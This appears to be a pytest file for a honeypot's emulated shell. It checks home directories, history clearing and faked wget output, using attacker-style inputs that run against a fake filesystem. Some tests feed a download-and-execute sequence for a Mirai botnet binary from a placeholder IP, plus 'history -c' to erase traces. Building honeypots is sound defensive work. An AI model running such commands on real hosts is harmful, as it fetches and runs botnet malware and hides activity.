"""The emulated shell shared by the SSH and Telnet honeypots."""

import asyncio
import sys

from conftest import HONEYPOTS

sys.path.insert(0, str(HONEYPOTS / "ssh"))
from commands import CommandProcessor  # noqa: E402
from fakefs import FakeFileSystem  # noqa: E402


def run(proc, cmd):
    return asyncio.run(proc.execute(cmd, "ALLOW", {}))


def test_session_starts_in_the_logged_in_users_home():
    for host, user, home in (("jenkins-01", "deploy", "/home/deploy"), ("iot-gw-01", "admin", "/home/admin"),
                             ("web-prod-01", "root", "/root"), ("web-prod-01", "j.harper", "/home/j.harper")):
        fs = FakeFileSystem(seed="t", hostname=host)
        fs.login(user)
        proc = CommandProcessor(fs, host, user)
        assert run(proc, "pwd").strip() == home, (host, user)
        run(proc, "cd /tmp")
        run(proc, "cd")
        assert run(proc, "pwd").strip() == home, (host, user)


def test_history_dash_c_clears_quietly():
    fs = FakeFileSystem(seed="t", hostname="web-prod-01")
    fs.login("j.harper")
    proc = CommandProcessor(fs, "web-prod-01", "j.harper")
    assert run(proc, "history").strip()          # the planted history is there
    assert run(proc, "history -c") == ""
    assert run(proc, "history").strip() == ""    # and gone afterwards


def test_wget_to_an_ip_does_not_pretend_to_resolve_it():
    fs = FakeFileSystem(seed="t", hostname="iot-gw-01")
    fs.login("root")
    proc = CommandProcessor(fs, "iot-gw-01", "root")
    out = run(proc, "wget http://198.51.100.7/bins/mirai.x86")
    assert "Resolving" not in out and "Connecting to 198.51.100.7:80" in out
    assert "Resolving update-cdn.example" in run(proc, "wget http://update-cdn.example/kit.sh")


def test_a_downloaded_file_can_be_run():
    fs = FakeFileSystem(seed="t", hostname="iot-gw-01")
    fs.login("root")
    proc = CommandProcessor(fs, "iot-gw-01", "root")
    run(proc, "cd /tmp")
    run(proc, "wget http://198.51.100.7/bins/mirai.x86")
    run(proc, "chmod 777 mirai.x86")
    assert "No such file" not in run(proc, "./mirai.x86 telnet.x86")
    assert "No such file" in run(proc, "./missing.bin")
